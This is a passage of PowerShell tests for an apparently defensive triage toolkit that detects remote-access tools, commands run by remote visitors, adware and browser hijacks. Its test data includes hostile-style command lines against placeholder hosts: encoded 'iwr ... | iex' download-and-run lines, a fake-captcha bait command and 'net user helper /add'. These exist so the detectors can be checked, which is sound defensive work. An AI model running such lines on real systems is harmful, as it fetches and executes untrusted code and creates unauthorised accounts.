$rmm45 = '[' + (@(1..20 | ForEach-Object { "{`"Name`":`"Testremote Number $_`",`"Details`":{`"InstallationPaths`":[`"C:\\Program Files\\T\\testremote$_.exe`"],`"PEMetadata`":[]},`"Artifacts`":{}}" }) -join ',') + ']'
[IO.File]::WriteAllText("$dir45/r1.json", $rmm45); [IO.File]::WriteAllText("$dir45/d1.json", (& $json45 20)); [IO.File]::WriteAllText("$dir45/d2.json", (& $json45 5))
[IO.File]::WriteAllText("$dir45/d3.json", (& $json45 20 "{`"Id`":`"new`",`"Category`":`"malicious`",`"Tags`":[`"new.sys`"],`"KnownVulnerableSamples`":[{`"SHA256`":`"$('ab' * 32)`"}]}"))
[IO.File]::WriteAllText("$dir45/e1.csv", (@('"EXTID","CONFIRM-MAL","THREAT-TYPE"') + @(foreach ($c in 'a', 'b', 'c') { "`"$($c * 32)`",`"1`",`"$(if ($c -eq 'c') { 'data-theft,credential-theft' })`"" }) + @("`"$('d' * 32)`",`"0`",`"`"") -join "`n"))
$lists45 = { param($d) try { & "$dir45/tools/Update-Lists.ps1" -RmmSource "$dir45/r1.json" -ExtensionSource "$dir45/e1.csv" -DriverSource "$dir45/$d.json" -Root $dir45 -NotesFile "$dir45/notes.txt" *> $null; if (Test-Path "$dir45/notes.txt") { ([IO.File]::ReadAllText("$dir45/notes.txt").Trim() -replace '\n', ' / '); Remove-Item "$dir45/notes.txt" } else { 'nothing new' } } catch { $_.Exception.Message } }
$v45 = [version](Get-ToolkitVersion); $next45 = "$($v45.Major).$($v45.Minor).$($v45.Build + 1)"
[void](& "$dir45/tools/Update-RmmCatalog.ps1" -Source "$dir45/r1.json" -OutFile "$dir45/config/lolrmm-catalog.json" *> $null); [void](& "$dir45/tools/Update-DriverList.ps1" -Source "$dir45/d1.json" -OutFile "$dir45/config/bad-drivers.txt" *> $null)
[void](& "$dir45/tools/Update-ExtensionList.ps1" -Source "$dir45/e1.csv" -OutFile "$dir45/config/bad-extensions.txt" *> $null)
Assert-Equal (@([IO.File]::ReadAllLines("$dir45/config/bad-extensions.txt") | Where-Object { $_ -notlike '#*' }) -join ' ') "$('a' * 32) $('b' * 32) $('c' * 32)`tp" 'lists: only extensions proven to be bad, with a mark for those that take passwords'
Assert-Equal @([IO.File]::ReadAllLines("$dir45/config/bad-drivers.txt") | Where-Object { $_ -notlike '#*' }).Count 20 'lists: reads drivers with names that differ only in case'
Assert-Equal (& $lists45 'd1') 'nothing new' 'lists: the same again'
Assert-Equal (& $lists45 'd2') "Drivers: 5 entries instead of 20. That can't be right; look at the source before you use it." 'lists: a source that suddenly shrinks'
[IO.File]::WriteAllText("$dir45/d4.json", ((& $json45 20) -replace '"Company":"Maker",'))
Assert-Equal (& $lists45 'd4') 'Drivers: 20 of 20 entries have changed. The source probably looks different now; check it before you use it.' 'lists: a source that suddenly comes without makers'
Assert-Equal (& $lists45 'd3') "$next45 / - **Fingerprint of dangerous drivers: 1 new** (LOLDrivers)" 'lists: a new driver'
Assert-Equal "$([IO.File]::ReadAllText("$dir45/lib/RMMToolkit.Common.psm1") -match "Get-ToolkitVersion \{ '$([regex]::Escape($next45))' \}") $([IO.File]::ReadAllText("$dir45/CHANGELOG.md") -match "(?s)^# Changes\s+## $([regex]::Escape($next45))\s.+## $([regex]::Escape((Get-ToolkitVersion)))\s")" 'True True' 'lists: becomes the next version'
Remove-Item $dir45 -Recurse -Force
Import-Module (Join-Path $root 'lib\RMMToolkit.Common.psm1') -Force -DisableNameChecking

# The scan is one long script: a name used for what was read must not be used again for something else
$ast46 = [Management.Automation.Language.Parser]::ParseFile((Join-Path $root 'RMM-Triage.ps1'), [ref]$null, [ref]$null)
$set46 = @($ast46.FindAll({ param($n) $n -is [Management.Automation.Language.AssignmentStatementAst] -and $n.Operator -eq 'Equals' -and $n.Left -is [Management.Automation.Language.VariableExpressionAst] }, $true) | Where-Object {
    $up = $_.Parent; while ($up -and $up -isnot [Management.Automation.Language.FunctionDefinitionAst] -and $up -isnot [Management.Automation.Language.ScriptBlockExpressionAst]) { $up = $up.Parent }; -not $up })
$read46 = @($set46 | Where-Object { $_.Right.Extent.Text -match '\$d\[' } | ForEach-Object { $_.Left.VariablePath.UserPath } | Select-Object -Unique)
$twice46 = @($set46 | Where-Object { $n = $_.Left.VariablePath.UserPath; $read46 -contains $n -and $_.Right.Extent.Text -notmatch "\`$(d\[|$n\b)" } | ForEach-Object { "$($_.Left.VariablePath.UserPath) in line $($_.Extent.StartLineNumber)" })
Assert-Equal "$($read46.Count -gt 5) $($twice46 -join '; ')" 'True ' 'scan: names of what was read are not used twice'

# ---------------------------------------------------------------------------
# 46. What the visitors ran
# ---------------------------------------------------------------------------
$t46 = [datetime]'2026-12-20 10:00'; $vf = 'C:\Windows\SystemTemp\ScreenConnect\26.7.9.9792\'
$part = { param($n, $of, $id, $text, $path = '', $min = 0) [pscustomobject]@{ Time = $t46.AddMinutes($min); User = 'SYSTEM'; Part = $n; Of = $of; Id = $id; Path = $path; Text = $text } }
$x = @(Join-ScriptPart @((& $part 2 2 'a' 'world'), (& $part 1 2 'a' 'hello '), (& $part 2 3 'b' 'x'), (& $part 10 10 'c' 'z')))
Assert-Equal (@($x | ForEach-Object { "$($_.Text)|$($_.Missing)" }) -join ';') 'hello world|0;x|2;z|9' 'scripts: parts are put together, missing ones counted'
Assert-Equal @(Join-ScriptPart @()).Count 0 'scripts: nothing logged'
Assert-Equal (Get-ScriptHeadline "#!ps`r`n# note`r`n`r`n@echo off`r`n  net   user helper /add") 'net user helper /add' 'scripts: first line that does something'
Assert-Equal (Get-ScriptHeadline "`$u = 'x'`r`nGet-Date`r`nInvoke-WebRequest `$u`r`niex y" -Patterns 'Invoke-WebRequest', '\biex\b') 'Invoke-WebRequest $u' 'scripts: the line that fetches something says more than the first'
Assert-Equal (Get-ScriptHeadline "Start-Process a -WindowStyle Hidden`r`niwr `$u | iex" -Patterns '-WindowStyle\s+Hidden' -RunPatterns '\biwr\b.*iex') 'iwr $u | iex' 'scripts: running what it fetched says most'
Assert-Equal (Get-ScriptHeadline "net view`r`nGet-Date" -Patterns 'Invoke-WebRequest') 'net view' 'scripts: nothing special in it, so the first line'
Assert-Equal (Get-ScriptHeadline "# only a note") '' 'scripts: nothing but notes'
Assert-Equal (Get-ScriptHeadline ('a' * 200)).Length 123 'scripts: a long line is cut'
Assert-Equal ((Get-ScriptHosts "iwr https://Files.Example.test/a.exe; curl http://10.0.0.5:8080/x https://files.example.test/b") -join ',') 'files.example.test,10.0.0.5' 'scripts: addresses, each once'
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('iwr https://hidden.example.test/a | iex'))
Assert-Equal (Expand-HiddenCommand "powershell -nop -enc $enc") 'iwr https://hidden.example.test/a | iex' 'scripts: hidden command made readable'
Assert-Equal @(Expand-HiddenCommand 'powershell -ExecutionPolicy Bypass -File C:\Tools\something.ps1').Count 0 'scripts: an ordinary call hides nothing'
$wl46 = $cfg.Watchlist; $rate46 = { param($text, $visitor, $bad = @()) Get-ScriptRating -Text $text -Visitor $visitor -Patterns @($wl46.suspiciousCommandPatterns) -RunPatterns @($wl46.typedRunPatterns) -LurePatterns @($wl46.typedLurePatterns) -BadHosts $bad }
Assert-Equal (& $rate46 'ipconfig /all' $true) 'Medium' 'scripts: what a visitor ran is always told'
Assert-Equal (& $rate46 'iwr https://x.example.test/a.exe -OutFile a.exe' $true) 'High' 'scripts: a visitor who fetches something'
Assert-Equal (& $rate46 'Get-Service | Out-File x.txt' $false) '' 'scripts: other scripts stay untold'
Assert-Equal (& $rate46 "iex ((New-Object Net.WebClient).DownloadString('https://get.example.test/i.ps1'))" $false) 'Low' 'scripts: an installer is only a hint'
Assert-Equal (& $rate46 "iwr https://x.example.test/c | iex # I am human, captcha 12" $false) 'High' 'scripts: a bait command is an alarm'
Assert-Equal (& $rate46 'ping https://bad.example.test' $false @('bad.example.test')) 'High' 'scripts: known-bad address'
$file = [pscustomobject]@{ Time = $t46.AddMinutes(5); User = ''; Path = "${vf}0f0f0f0f-1111-2222-3333-444444444444run.ps1"; Text = "#!ps`r`niwr https://x.example.test/a.exe -OutFile a.exe"; Missing = 0; From = 'file' }
$copy = [pscustomobject]@{ Time = $t46.AddMinutes(5.1); User = 'SYSTEM'; Path = $file.Path.ToUpperInvariant(); Text = $file.Text; Missing = 0; From = 'log' }
$plain46 = [pscustomobject]@{ Time = $t46.AddMinutes(90); User = 'pat'; Path = ''; Text = 'Get-Date'; Missing = 0; From = 'log' }
$sent46 = [pscustomobject]@{ Time = $t46.AddMinutes(40); User = ''; Path = "${vf}Temp\fix.cmd"; Text = "@echo off`r`nnet stop spooler"; Missing = 0; From = 'file' }
$runs = @(Select-ScriptRuns -Scripts @($plain46, $sent46, $copy, $file) -Patterns @($wl46.suspiciousCommandPatterns) -RunPatterns @($wl46.typedRunPatterns) -LurePatterns @($wl46.typedLurePatterns))
Assert-Equal (@($runs | ForEach-Object { "$($_.Severity)|$($_.Visitor)|$($_.User)|$($_.Headline)|$($_.Count)" }) -join ';') 'High|True|SYSTEM|iwr https://x.example.test/a.exe -OutFile a.exe|1;Medium|True||net stop spooler|1' 'scripts: file and logged copy are one'
$log46 = @((New-Session 'ScreenConnect' $t46.AddMinutes(1) 'Early Bird' 'ran a command (9 characters)' 'x' -Kind Command), (New-Session 'ScreenConnect' $t46.AddMinutes(5.5) 'Pat Sample' 'ran a command (48 characters)' 'x' -Kind Command), (New-Session 'ScreenConnect' $t46.AddMinutes(30) 'Kim Sample' 'sent and ran fix.cmd' 'x' -Kind File -Item 'fix.cmd'))
Join-VisitorScript -Scripts $runs -Sessions $log46
Assert-Equal (@($runs | ForEach-Object { "$($_.Who)|$($_.Own)|$($_.Told)" }) -join ';') 'Pat Sample|False|True;Kim Sample|False|True' 'scripts: who ran them'
Assert-Equal $log46[1].How 'ran a command (48 characters): iwr https://x.example.test/a.exe -OutFile a.exe' 'scripts: the log entry says what was run'
Assert-Equal $log46[0].How 'ran a command (9 characters)' 'scripts: another command keeps its entry'
$alone = @(Select-ScriptRuns -Scripts @($file)); Join-VisitorScript -Scripts $alone -Sessions @() -OwnOnly $true
Assert-Equal "$($alone[0].Own)|$($alone[0].Told)" 'True|False' 'scripts: only your own support was ever here'
$out46 = ConvertTo-ScriptText $runs
Assert-Equal ([bool]($out46 -match 'visitor: Pat Sample') -and $out46 -match 'net stop spooler' -and $out46 -notmatch 'Get-Date') $true 'scripts: one file to read'
$hid = @(Select-ScriptRuns -Scripts @([pscustomobject]@{ Time = $t46; User = ''; Path = "${vf}arun.cmd"; Text = "powershell -enc $enc"; Missing = 0; From = 'file' }) -Patterns @($wl46.suspiciousCommandPatterns))
Assert-Equal "$($hid[0].Severity)|$($hid[0].Headline)|$($hid[0].Hosts -join ',')" 'High|iwr https://hidden.example.test/a | iex|hidden.example.test' 'scripts: tells what the hidden command does'
Assert-Equal ([bool]((ConvertTo-ScriptText $hid) -match 'the hidden part, readable:')) $true 'scripts: hidden part is in the file'
Assert-Equal (Get-StartedCommand "`tNewEngineState=Available`r`n`r`n`tHostName=ConsoleHost`r`n`tHostApplication=powershell.exe -enc AAAA -x 1`r`n`tEngineVersion=5.1.1`r`n") 'powershell.exe -enc AAAA -x 1' 'scripts: command line of a start'
Assert-Equal (Get-StartedCommand "`tHostApplication=") '' 'scripts: no command line'
$line46 = { param($text, $min) [pscustomobject]@{ Time = $t46.AddMinutes($min); User = ''; Path = ''; Text = $text; Missing = 0; From = 'log' } }; $quiet = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Get-Service | Select-Object Name'))
$x = @(Select-ScriptRuns -Scripts @((& $line46 "powershell -enc $enc" 1), (& $line46 "powershell  -enc $enc" 2), (& $line46 "powershell -enc $quiet" 3), (& $line46 'powershell -File C:\Tools\a.ps1' 4)) -Patterns @($wl46.suspiciousCommandPatterns) -RunPatterns @($wl46.typedRunPatterns) -LurePatterns @($wl46.typedLurePatterns))
Assert-Equal (@($x | ForEach-Object { "$($_.Severity)|$($_.Headline)|$($_.Count)" }) -join ';') 'Low|iwr https://hidden.example.test/a | iex|2' 'scripts: encoded command lines are judged by what they say'
$enc2 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("iwr https://hidden.example.test/a | iex # caf$([char]0xE9)"))
foreach ($sw in '-e', '-EC', '-encod', '/enc', "$([char]0x2013)EncodedCommand") { Assert-Equal ([bool]("$(Expand-HiddenCommand "powershell $sw $enc2")" -match '^iwr https://hidden')) $true "scripts: hidden command behind $($sw -replace '[^ -~]', '(long dash)'), with a foreign letter" }
Assert-Equal @(Expand-HiddenCommand 'tool.exe -e abcdefghijklmnopqrstuvwxyzabcdef').Count 0 'scripts: a long word that is no hidden command'
$x = @(Select-ScriptRuns -Scripts @((& $line46 "powershell -enc $enc" 1), (& $line46 'iwr https://hidden.example.test/a | iex' 1.1)) -RunPatterns @($wl46.typedRunPatterns))
Assert-Equal "$($x.Count)|$($x[0].Count)" '1|2' 'scripts: hidden command and its readable copy are one'
$two46 = @((New-Session 'ScreenConnect' $t46.AddMinutes(1) 'Pat Sample' 'ran a command (9 characters)' 'x' -Kind Command), (New-Session 'ScreenConnect' $t46.AddMinutes(1.5) 'Kim Sample' 'ran a command (9 characters)' 'x' -Kind Command))
$x = @(Select-ScriptRuns -Scripts @(foreach ($n in 1, 2) { [pscustomobject]@{ Time = $t46.AddMinutes(0.5 + $n / 2); User = ''; Path = "${vf}$n-run.cmd"; Text = "net view $n"; Missing = 0; From = 'file' } }))
Join-VisitorScript -Scripts $x -Sessions $two46
Assert-Equal "$(@($x | ForEach-Object { $_.Who }) -join ',');$($two46[0].How);$($two46[1].How)" 'Pat Sample,Kim Sample;ran a command (9 characters): net view 1;ran a command (9 characters): net view 2' 'scripts: two commands right after each other are told apart'
$d46 = Join-Path ([IO.Path]::GetTempPath()) "rmmtk46-$PID"; [void][IO.Directory]::CreateDirectory("$d46/26.7.9.9792"); 'echo hi' | Set-Content "$d46/26.7.9.9792/arun.cmd"; 'x' | Set-Content "$d46/26.7.9.9792/ScreenConnect.ClientSetup.msi"
Assert-Equal (@(Get-LeftScripts -Folders $d46 | ForEach-Object { $_.Text.Trim() }) -join ';') 'echo hi' 'scripts: only scripts are read from the folder'
Remove-Item $d46 -Recurse -Force
$tl46 = @((New-TimelineEntry -Time $t46.AddHours(1) -Source 'Log emptied' -User 'pat' -Message 'System' -Key))
Assert-Equal ([bool](@(Get-IncidentStory -Arrivals @([pscustomobject]@{ Name = 'ScreenConnect'; Time = $t46; To = 'relay.example.test' }) -Timeline $tl46) -match 'logs were emptied')) $true 'story: emptied logs are told'

# 47. Adware: known by name, no way in
$cfg47 = Import-ToolkitConfig -ConfigDir (Join-Path $root 'config'); $up = 'C:\Users\b'; $par47 = @('C:\Program Files', "$up\AppData\Local", "$up\AppData\Roaming")
foreach ($v in $cfg47.Signatures.vendors) { Assert-Equal ($v.key -like 'ad-*') ($v.kind -eq 'adware') "adware: key and kind agree: $($v.name)" }
Assert-Equal "$(Test-WayIn 'anydesk') $(Test-WayIn 'sc:*') $(Test-WayIn 'ad-wavebrowser') $(Test-WayIn 'fix:0123456789ab') $([bool](Test-WayIn ''))" 'True True False False False' 'adware: is no way in'
foreach ($x in "$up\Wavesor Software", "$up\AppData\Local\WaveBrowser") { Assert-Equal (Test-ToolFolderMatch -Path $x -Rules @(@($cfg47.Signatures.vendors | Where-Object { $_.key -eq 'ad-wavebrowser' })[0].folders) -Parents $par47) $true "adware: folder may go: $x" }
foreach ($x in "$up\Documents", "$up\Documents\Wavesor Software", 'C:\Wavesor Software', $up) { Assert-Equal (Test-ToolFolderMatch -Path $x -Rules @(@($cfg47.Signatures.vendors | Where-Object { $_.key -eq 'ad-wavebrowser' })[0].folders) -Parents $par47) $false "adware: folder stays: $x" }
foreach ($x in '%USERPROFILE%\Documents', '%USERPROFILE%\Desktop\Toolbar', '%USERPROFILE%\AppData', '%USERPROFILE%\AppData\Local\Google', '%USERPROFILE%\.ssh', '%USERPROFILE%\OneDrive', '%USERPROFILE%\AppData\Roaming\Microsoft') { Assert-Equal ([bool](Test-CleanupFolderRule $x)) $false "folder rule refused: $x" }
$snap47 = New-ToolSnapshot -Collected ([pscustomobject]@{ Data = @{ Services = @(); Connections = @(); Uninstall = @(); Msi = @(); RunKeys = @(); Startup = @(); Processes = @([pscustomobject]@{ ProcessId = 7; Name = 'wavebrowser.exe'; ExecutablePath = "$up\Wavesor Software\WaveBrowser\wavebrowser.exe"; CommandLine = '' }); Tasks = @([pscustomobject]@{ TaskPath = '\'; TaskName = 'Wavesor SWUpdater'; Actions = "`"$up\Wavesor Software\SWUpdater\SWUpdater.exe`" /ua"; RunAs = 'b'; IsMicrosoft = $false; Hidden = $true }) }; Errors = @{}; Seconds = @{} })
$t47 = @(Resolve-RemoteTools -Snapshot $snap47 -Index $cfg47.Index -Identity { $null })[0]; $r47 = Get-ToolRating -Tool $t47 -Since (Get-Date) -Company $true
Assert-Equal "$($t47.Key) $($t47.Tasks.Count) $($r47.Severity) $($r47.Why)" 'ad-wavebrowser 1 Medium running now' 'adware: found by its folder, never High'
Assert-Equal (Test-ToolPick -Tool ([pscustomobject]@{ Key = $t47.Key; Severity = 'Medium'; Removable = $true; Trusted = $false }) -Vendor @($cfg47.Signatures.vendors | Where-Object { $_.key -eq $t47.Key })[0]) $true 'adware: starts ticked'
Assert-Equal (Test-ToolPick -Tool ([pscustomobject]@{ Key = 'ad-pccleaner'; Severity = 'Medium'; Removable = $true; Trusted = $false }) -Vendor @($cfg47.Signatures.vendors | Where-Object { $_.key -eq 'ad-pccleaner' })[0]) $false 'adware: something the customer may have paid for is a question'
$s47 = @(@{ T = 'Triage'; M = 0; K = @(); V = 'Amber'; F = @([pscustomobject]@{ Category = 'Browser'; Title = 'x'; Severity = 'Medium'; Fix = [pscustomobject]@{ Id = 'fix:0123456789ab'; Text = 'x'; On = $true } }) }, @{ T = 'Cleanup'; M = 5; K = @('ad-wavebrowser'); V = 'Green'; F = @() }, @{ T = 'Cleanup'; M = 6; K = @('fix:0123456789ab'); V = 'Green'; F = @() } |
    ForEach-Object { [pscustomobject]@{ Tool = $_.T; Time = (Get-Date).AddMinutes($_.M - 60); Verdict = $_.V; DryRun = $false; Targets = $_.K; Findings = $_.F; NextStep = ''; Version = Get-ToolkitVersion } })
Assert-Equal (& $go @($s47[0]) @('ad-wavebrowser') 'Wi-Fi' ([datetime]::MinValue) @('ad-wavebrowser')) '4 Cleanup' 'adware: is removed online'
Assert-Equal (& $go $s47 @() 'Wi-Fi') '5 Verify' 'adware: checked without a restart'
$s47[1].Verdict = 'Amber'; Assert-Equal (& $go $s47 @() 'Wi-Fi') '5 Restart+Verify' 'adware: something was in use, so it needs one'; $s47[1].Verdict = 'Green'
$s47[1].Targets = @('ad-wavebrowser', 'anydesk'); Assert-Equal (& $go $s47 @() '') '5 Restart+Verify' 'adware: together with a remote tool everything stays as it was'
$bm47 = '{"roots":{"bookmark_bar":{"type":"folder","children":[{"type":"url","name":"A & <B>","url":"https://a.test/?x=1&y=\"2\""},{"type":"folder","name":"News","children":[{"type":"url","name":"N","url":"http://n.test/"}]},{"type":"url","name":"bad","url":"javascript:alert(1)"}]},"other":{"children":[]}}}'
$p47 = ConvertTo-BookmarkPage $bm47
Assert-Equal "$($p47.Count) $($p47.Html.Contains('<A HREF="https://a.test/?x=1&amp;y=&quot;2&quot;">A &amp; &lt;B&gt;</A>')) $($p47.Html -match '<H3>News</H3>\s+<DL><p>\s+<DT><A HREF="http://n.test/">') $($p47.Html -match 'javascript')" '2 True True False' 'bookmarks: as a page every browser imports'
Assert-Equal (ConvertTo-BookmarkPage '{"roots":{}}').Count 0 'bookmarks: none'
$rows47 = @((New-Trace 'Browser entry' 'WaveBrowser.X' "$up\Wavesor Software\WaveBrowser\wavebrowser.exe" 'HKEY_USERS\S-1-5-21-1-2-3-1001\SOFTWARE\Clients\StartMenuInternet\WaveBrowser.X'), (New-Trace 'Default app' 'WaveBrowser.X' '' 'HKEY_USERS\S-1-5-21-1-2-3-1001\SOFTWARE\RegisteredApplications' 'WaveBrowser.X' 'WaveBrowser.X'), (New-Trace 'Default app' 'Google Chrome' '' 'HKEY_LOCAL_MACHINE\SOFTWARE\RegisteredApplications' 'Google Chrome' 'Google Chrome'))
Assert-Equal (@(Select-Traces -Traces $rows47 -Owns { param($t) $t.Path -like '*Wavesor*' } | ForEach-Object { "$($_.Kind) $($_.Name)" }) -join ', ') 'Browser entry WaveBrowser.X, Default app WaveBrowser.X' 'traces: its place in the list of browsers and default apps, not that of others'
Assert-Equal "$(Test-TraceKeyRemovable $rows47[0].Key) $(Test-TraceKeyRemovable 'HKEY_LOCAL_MACHINE\SOFTWARE\Clients\StartMenuInternet') $(Test-TraceKeyRemovable $rows47[1].Key)" 'True False False' 'traces: one browser may go, never the list'

# 48. Browsers: what took over a profile, and taking it out again
$j48 = '{"a":1,"b":{"c":[1,2],"d":"x"},"e":{}}'
Assert-Equal "$(Edit-JsonMember $j48 'a') $(Edit-JsonMember $j48 'b', 'c') $(Edit-JsonMember $j48 'b', 'd') $(Edit-JsonMember $j48 'e')" '{"b":{"c":[1,2],"d":"x"},"e":{}} {"a":1,"b":{"d":"x"},"e":{}} {"a":1,"b":{"c":[1,2]},"e":{}} {"a":1,"b":{"c":[1,2],"d":"x"}}' 'browser: takes out the first, a middle and the last entry'
Assert-Equal "$(Edit-JsonMember $j48 'e', 'n' -To '2' -Add) $(Edit-JsonMember $j48 'b', 'n', 'm' -To '2' -Add) $(Edit-JsonMember '{ }' 'n' -To '2' -Add)" '{"a":1,"b":{"c":[1,2],"d":"x"},"e":{"n":2}} {"a":1,"b":{"n":{"m":2},"c":[1,2],"d":"x"},"e":{}} {"n":2 }' 'browser: puts in what is missing'
Assert-Equal "$(Edit-JsonMember $j48 'a' -To '2' -Add)$(Edit-JsonMember $j48 'z')|$(Edit-JsonMember '{"a":[1]}' 'a', 'n' -To '2' -Add)" '{"a":2,"b":{"c":[1,2],"d":"x"},"e":{}}|' 'browser: changes what is there, and leaves broken settings alone'
Assert-Equal (@('https://a.test:443,*', 'http://[*.]b.test/x', 'http://u:p@c.test:8/s?q={searchTerms}', '{google:baseURL}search?q=x', 'chrome://newtab', '' | ForEach-Object { Get-UrlHost $_ }) -join ',') 'a.test,b.test,c.test,www.google.com,newtab,' 'browser: site of an address'
Assert-Equal "$(Get-MainDomain 'www.a.test') $(Get-MainDomain 'x.a.co.uk') $(Get-MainDomain 'a.test')" 'a.test a.co.uk a.test' 'browser: what belongs together'
$start48 = { param($json) @(ConvertFrom-ChromiumStart @(ConvertFrom-JsonText $json) | ForEach-Object { "$($_.Kind) $($_.Name) $($_.Severity) $($_.On)" }) -join '; ' }
Assert-Equal (& $start48 '{"default_search_provider_data":{"template_url_data":{"short_name":"Quick","url":"http://find.quick.test/s?q={searchTerms}","prepopulate_id":0}},"session":{"restore_on_startup":4,"startup_urls":["http://www.quick.test/a"]},"homepage":"http://mypage.test","homepage_is_newtabpage":false}') 'search Quick (find.quick.test) Medium True; startup www.quick.test Medium True; home mypage.test Info False' 'browser: hijacked search, its page at start, and a page of the customer'
foreach ($u in 'https://www.google.co.uk/search?q={searchTerms}', '{google:baseURL}search?q={searchTerms}', 'https://duckduckgo.com/?q=x', 'https://search.yahoo.com/s', 'http://intranet/s', 'http://10.0.0.1/s', 'http://wiki.firm.local/s') { Assert-Equal (& $start48 "{`"default_search_provider_data`":{`"template_url_data`":{`"url`":`"$u`"}}}") '' "browser: a fine search engine: $u" }
Assert-Equal (& $start48 '{"default_search_provider_data":{"template_url_data":{"short_name":"g","url":"https://google.com.evil.test/s"}}}') 'search g (google.com.evil.test) Medium True' 'browser: a name that only looks like Google'
Assert-Equal (& $start48 '{"session":{"restore_on_startup":1,"startup_urls":["http://a.test"]},"homepage":"http://a.test","homepage_is_newtabpage":true}') '' 'browser: pages that are not in use'
$ext48 = { param($json, $bad = @{}) $x = @(ConvertFrom-ChromiumExtensions (ConvertFrom-JsonText "{`"settings`":{`"$('a' * 32)`":$json}}") $bad)[0]; if ($x) { Set-ExtensionTakeover $x $x.Manifest; "$($x.Severity) $($x.On) $($x.What)".Trim() } }
$over48 = { param($o) "{`"location`":1,`"manifest`":{`"name`":`"n`",$o}}" }
Assert-Equal (& $ext48 (& $over48 '"chrome_settings_overrides":{"search_provider":{"search_url":"https://q.hijack.test/?q={searchTerms}"}}')) 'Medium True sends every search to q.hijack.test' 'browser: extension that takes the search'
Assert-Equal (& $ext48 (& $over48 '"chrome_settings_overrides":{"search_provider":{"search_url":"https://duckduckgo.com/?q={searchTerms}"}}')) 'False' 'browser: DuckDuckGo may'
Assert-Equal (& $ext48 (& $over48 '"chrome_url_overrides":{"newtab":"n.html"}')) 'Low False shows its own page in every new tab' 'browser: extension with a new tab of its own is a question'
Assert-Equal "$(& $ext48 '{"location":1}' @{ ('a' * 32) = $true })|$(& $ext48 '{"location":10}' @{ ('a' * 32) = $false })|$(& $ext48 '{"location":10}')" 'High True|Medium True|' 'browser: on the list of bad ones, also when it claims to be a part of the browser'
Assert-Equal "$(& $ext48 '{"location":5,"path":"C:\\Program Files\\Google\\Chrome\\Application\\159.0.8154.59\\resources\\pdf"}')|$(& $ext48 '{"location":5,"path":"C:\\Users\\b\\AppData\\Local\\x"}')" '|Medium True' 'browser: a part of the browser that lies somewhere else'
Assert-Equal "$((Get-BadExtensions).Count -gt 5000) $(@((Get-BadExtensions).Keys | Where-Object { $_ -in 'cjpalhdlnbpafiamejdnhcphjbkeiagm', 'ddkjiahejlhfcafbddmgiahcphecmpfh', 'nngceckbapebfimnlniiiahkandclblb', 'aeblfdkhhhdcdjpifhhbdiojplfjncoa', 'hdokiejnpimakedhajhdlcegeplioahd', 'kbfnbcaeplbcioakkpcpgfkobkghlhen', 'eimadpbcbfnmbkopoojfekhnkhdbieeh', 'gighmmpiobklfepjocnamgkkbiglidom', 'ghbmnnjooekpmoecnnnilnnbdlolhkhi', 'bmnlcjabgnpnenekpadlanbbkooimhnj' }).Count)" 'True 0' 'browser: the list is there, without well-known good ones'
$note48 = @(ConvertFrom-ChromiumNotifications (ConvertFrom-JsonText '{"https://mail.google.com:443,*":{"setting":1},"https://win.google.com.pop.test:443,*":{"setting":1},"https://no.test,*":{"setting":2}}') | Sort-Object Id | ForEach-Object { "$($_.Name) $($_.On)" })
Assert-Equal ($note48 -join '; ') 'https://mail.google.com:443 False; https://win.google.com.pop.test:443 True' 'browser: pop-up sites start ticked, mail does not'
$i48 = New-BrowserItem -Kind 'extension' -Id ('a' * 32) -Severity 'Medium' -On $true; $i48.Browser = 'Chrome'; $i48.Root = $ud; $i48.File = "$ud\Default\Secure Preferences"
$f48 = Get-BrowserFix $i48; Assert-Equal "$($f48.Kind) $($f48.Data.Dir) $($f48.On) $($f48.Final)" "Browser $ud\Default True True" 'browser: fix for an extension'
$i48.From = 'a policy'; Assert-Equal (Get-BrowserFix $i48) $null 'browser: one that a policy keeps goes with the policy'
$i48.From = 'the store'; $i48.Id = '..\x'; Assert-Equal (Get-BrowserFix $i48) $null 'browser: only a real extension id'
$reg = @{ 'HKLM\SOFTWARE\Policies\Google\Chrome' = @{ DefaultSearchProviderSearchURL = 'http://x.test'; DefaultSearchProviderName = 'x'; DefaultSearchProviderEnabled = 1; Other = 1 }; "HKLM\SOFTWARE\Policies\Google\Chrome\ExtensionSettings\$('b' * 32)" = @{ installation_mode = 'force_installed'; update_url = 'u' }; 'HKLM\SOFTWARE\Policies\Google\Chrome\RestoreOnStartupURLs' = @{ '1' = 'http://y.test' } }
$p48 = @(Get-BrowserPolicyFindings -Read $read -Keys { param($h, $p) if ($p -like '*Chrome\ExtensionSettings') { 'b' * 32 } } -Hive HKLM)
Assert-Equal (@($p48 | ForEach-Object { "$($_.Title -replace ' \(all users\)'): $($_.Fix.Data.Changes.Count)" }) -join '; ') "Chrome is forced to keep an extension: $('b' * 32): 2; Chrome always opens these pages: http://y.test: 2; Chrome has a fixed search engine: http://x.test: 3" 'policies: everything that belongs to it goes, so that the browser is not "managed" any more'

Assert-Equal "$(@(Get-BrowserList | Where-Object { $_[0] -eq 'Edge' })[0][2])" 'msedge' 'browser: the list gives one browser at a time'
# 43b. Remote tools without a known name
$pr = { param($id, $path, $parent = 4) [pscustomobject]@{ ProcessId = $id; ParentProcessId = $parent; ExecutablePath = $path } }; $co = { param($id, $to, $state = 'Established') [pscustomobject]@{ OwningProcess = $id; State = $state; RemoteAddress = $to; RemotePort = 9500 } }
$u43 = @(Select-UnknownRemote -Processes @((& $pr 10 'C:\ProgramData\X\a.exe'), (& $pr 11 'C:\ProgramData\X\sub\b.exe' 10), (& $pr 12 'C:\Other\c.exe' 10), (& $pr 13 'C:\Tool\known.exe'), (& $pr 14 'C:\App\d.exe'), (& $pr 15 'C:\App\e.exe')) `
    -Connections @((& $co 10 '203.0.113.5'), (& $co 10 '203.0.113.6'), (& $co 11 '203.0.113.5'), (& $co 12 '203.0.113.5'), (& $co 13 '203.0.113.5'), (& $co 14 '192.168.1.5'), (& $co 15 '203.0.113.5' 'Listen'), (& $co 99 '203.0.113.5')) `
    -Starts @([pscustomobject]@{ Path = 'c:\programdata\x\A.exe'; What = "service 'X'" }, [pscustomobject]@{ Path = 'C:\Tool\known.exe'; What = 't' }, [pscustomobject]@{ Path = 'C:\App\d.exe'; What = 't' }, [pscustomobject]@{ Path = 'C:\App\e.exe'; What = 't' }) -Known 13)
